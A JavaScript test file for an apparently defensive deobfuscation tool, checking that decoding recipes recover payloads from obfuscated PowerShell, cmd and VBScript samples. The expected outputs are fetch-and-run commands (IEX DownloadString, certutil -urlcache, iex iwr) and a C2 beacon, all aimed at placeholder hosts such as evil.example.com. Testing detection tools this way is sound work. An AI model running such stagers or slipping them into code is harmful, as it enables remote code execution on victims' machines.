'use strict';
// scratch-worked-examples.test.js — the scratchpad on the repo's own
// obfuscated samples: for each, the recipe an analyst writes to get from
// the file to its payload (as data), the payload it must reach, and how
// far Loupe's automatic deobfuscation gets on its own (Auto pressed until
// it has nothing more to add). Where Auto stops short, the hand steps are
// what finishes the job; `handEdits` counts the steps that needed the
// analyst to edit text by hand. Together the stops are the to-do list for
// the decoders.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { loadScratch } = require('../helpers/scratch-modules.js');

const { ScratchOps: O, ScratchRecipe: R } = loadScratch();
const REPO = path.resolve(__dirname, '..', '..');

// A scope or an edit given with `start` / `at` 0 is placed where its
// text is (the engine looks for it), so the recipes stay readable.
const sel = (text, mode) => ({ start: 0, end: 0, text, mode: mode || 'replace' });
const edit = (del, ins) => ({ splices: [{ at: 0, del, ins, pre: '' }] });

const EXAMPLES = [
  {
    file: 'examples/windows-scripts/encoded-powershell.bat',
    style: 'cmd.exe launching PowerShell -EncodedCommand (Base64 of UTF-16LE)',
    steps: [
      { op: 'extract', params: { what: 'base64', which: 'longest', min: 40 } },
      { op: 'from-ps-encoded' },
    ],
    handEdits: 0,
    expect: "IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com/payload.ps1')",
    indicator: 'http://evil.example.com/payload.ps1',
    autoReaches: true,
  },
  {
    file: 'examples/encoded-payloads/ps-gzip-stager.txt',
    style: 'PowerShell GZipStream stager',
    steps: [
      { op: 'extract', params: { what: 'base64', which: 'longest', min: 40 } },
      { op: 'ps-compressed' },
    ],
    handEdits: 0,
    expect: /Write-Host hello from gzip stager/,
    autoReaches: true,
  },
  {
    file: 'examples/encoded-payloads/nested-b64-zlib-url.vbs',
    style: 'VBScript carrying Base64 of zlib of VBScript',
    steps: [
      { op: 'extract', params: { what: 'base64', which: 'longest', min: 40 } },
      { op: 'from-base64' },
      { op: 'inflate' },
    ],
    handEdits: 0,
    expect: /objHTTP\.Open "GET", "http:\/\/c2\.example\.net\/beacon\?id=WORKSTATION01"/,
    indicator: 'http://c2.example.net/beacon?id=WORKSTATION01',
    autoReaches: true,
  },
  {
    file: 'examples/windows-scripts/cmd-obfuscation.bat',
    style: 'cmd.exe carets, set-variable concatenation, %VAR:~n,m% substrings',
    steps: [{ op: 'deob-cmd' }],
    handEdits: 0,
    expect: /echo certutil -urlcache -split -f http:\/\/evil\.example\.com\/payload\.exe/,
    indicator: 'http://evil.example.com/payload.exe',
    autoReaches: true,
  },
  {
    file: 'examples/encoded-payloads/js-string-array-obfuscation.js',
    style: 'JavaScript obfuscator.io string array',
    steps: [{ op: 'deob-js' }],
    handEdits: 0,
    // The evaluator writes the code each sink runs in its place; the
    // string-array reader writes the call with its argument resolved.
    expect: /eval runs this code \(decoded by Loupe\): \*\/\s+http:\/\/malicious\.example\/payload\.exe|eval\("http:\/\/malicious\.example\/payload\.exe"\)/,
    indicator: 'http://malicious.example/payload.exe',
    autoReaches: true,
  },
  {
    // A five-byte key: Loupe's XOR guess tries one-byte keys only, so the
    // hand recipe names the key. Auto runs the PowerShell evaluator, which
    // reads the key and the loop from the script.
    file: 'examples/encoded-payloads/ps-xor-key-loop.ps1',
    style: 'PowerShell -bxor loop with a multi-byte key in the script',
    steps: [
      { op: 'extract', params: { what: 'base64', which: 'longest', min: 40 } },
      { op: 'from-base64' },
      { op: 'xor', params: { key: 'L0up3', keyFormat: 'text' } },
    ],
    handEdits: 0,
    expect: "IEX (New-Object Net.WebClient).DownloadString('http://update.example.invalid/stage2.ps1')",
    indicator: 'http://update.example.invalid/stage2.ps1',
    autoReaches: true,
  },
  {
    // By hand: the AES step with the key and IV from the script. Auto runs
    // the PowerShell evaluator, which decrypts with them and puts the code
    // in place of the Invoke-Expression (in the script, not on its own).
    file: 'examples/encoded-payloads/ps-aes-stage.ps1',
    style: 'PowerShell AES-CBC stage with key and IV in the script',
    steps: [
      { op: 'extract', params: { what: 'regex', pattern: "\\$enc = '([^']+)'" } },
      { op: 'from-base64' },
      { op: 'aes-decrypt', params: { mode: 'cbc', key: 'b0xvdXBlU2NyYXRjaHBhZEtleS0yNTYtYml0cyEhIao=', keyFormat: 'base64', iv: 'ABEiM0RVZneImaq7zN3u/w==', ivFormat: 'base64' } },
      { op: 'from-utf16' },
    ],
    handEdits: 0,
    expect: /^Start-BitsTransfer -Source https:\/\/cdn\.example\.invalid\/update\.exe /,
    autoExpect: /^Start-BitsTransfer -Source https:\/\/cdn\.example\.invalid\/update\.exe /m,
    indicator: 'https://cdn.example.invalid/update.exe',
    autoReaches: true,
  },
  {
    // By hand: each literal decoded in its place, then the call around it
    // unwrapped. Auto runs Loupe's VBScript evaluator, which does it all.
    file: 'examples/windows-scripts/vbs-chr-strreverse.vbs',
    style: 'VBScript Chr() codes, StrReverse and Replace() junk',
    steps: [
      { op: 'char-codes' },
      { op: 'reverse', scope: sel('"dilavni.elpmaxe.sdaolnwod"') },
      { op: 'unwrap-call', params: { name: 'StrReverse' }, scope: sel('StrReverse("downloads.example.invalid")') },
      { op: 'replace', params: { find: '@', with: '' }, scope: sel('Replace("/s@ta@ge@2.p@s1", "@", "")') },
      { op: 'unwrap-call', params: { name: 'Replace' }, scope: sel('Replace("/stage2.ps1", "", "")') },
      { op: 'fold-concat', params: { lang: 'vbs' } },
    ],
    handEdits: 0,
    expect: /u = "https:\/\/downloads\.example\.invalid\/stage2\.ps1"/,
    indicator: 'https://downloads.example.invalid/stage2.ps1',
    autoReaches: true,
  },
  {
    file: 'examples/windows-scripts/vbs-chr-strreverse.vbs',
    style: 'VBScript Chr() codes, StrReverse and Replace() junk, in one step',
    steps: [{ op: 'deob-vbs' }],
    handEdits: 0,
    expect: /sh\.Run "powershell -NoProfile -c ""iex \(iwr 'https:\/\/downloads\.example\.invalid\/stage2\.ps1'\)""", 0, False/,
    indicator: 'https://downloads.example.invalid/stage2.ps1',
    autoReaches: true,
  },
];

const read = (rel) => fs.readFileSync(path.join(REPO, rel));

async function runRecipe(input, steps) {
  const r = R.fromJSON(O.bytes(new Uint8Array(input)), steps);
  const res = await R.run(r);
  for (let i = 0; i < res.length; i++) assert.equal(res[i].status, 'ok', 'step ' + (i + 1) + ' (' + steps[i].op + '): ' + (res[i].error || ''));
  return O.asText(res[res.length - 1].value);
}

// Press Auto until it adds nothing; the text it ends with.
async function autoAll(input) {
  let value = O.bytes(new Uint8Array(input));
  for (let round = 0; round < 4; round++) {
    const a = await R.auto(value);
    if (!a.steps.length) break;
    const r = R.create(value);
    for (const s of a.steps) R.addStep(r, s.op, s.params, null, { scope: s.scope || null });
    const res = await R.run(r);
    const last = res[res.length - 1];
    if (!last || last.status !== 'ok' || O.asText(last.value) === O.asText(value)) break;
    value = last.value;
  }
  return O.asText(value);
}

for (const ex of EXAMPLES) {
  test('worked example: ' + ex.style + ' (' + path.basename(ex.file) + ', ' + ex.steps.length + ' steps, ' + ex.handEdits + ' by hand)', async () => {
    const input = read(ex.file);
    const final = await runRecipe(input, ex.steps);
    if (typeof ex.expect === 'string') assert.equal(final, ex.expect);
    else assert.match(final, ex.expect);
    if (ex.indicator) assert.ok(O.indicators(final).some(i => i.value === ex.indicator), 'indicator ' + ex.indicator);
    assert.equal(ex.steps.filter(s => s.edit).length, ex.handEdits);
    // How far Loupe gets on its own.
    const auto = await autoAll(input);
    const want = ex.autoExpect || ex.expect;
    const reached = typeof want === 'string' ? auto.includes(want) : want.test(auto);
    assert.equal(reached, ex.autoReaches, 'Auto ' + (ex.autoReaches ? 'should' : 'should not') + ' reach the payload; it ended with: ' + auto.slice(-200));
  });
}
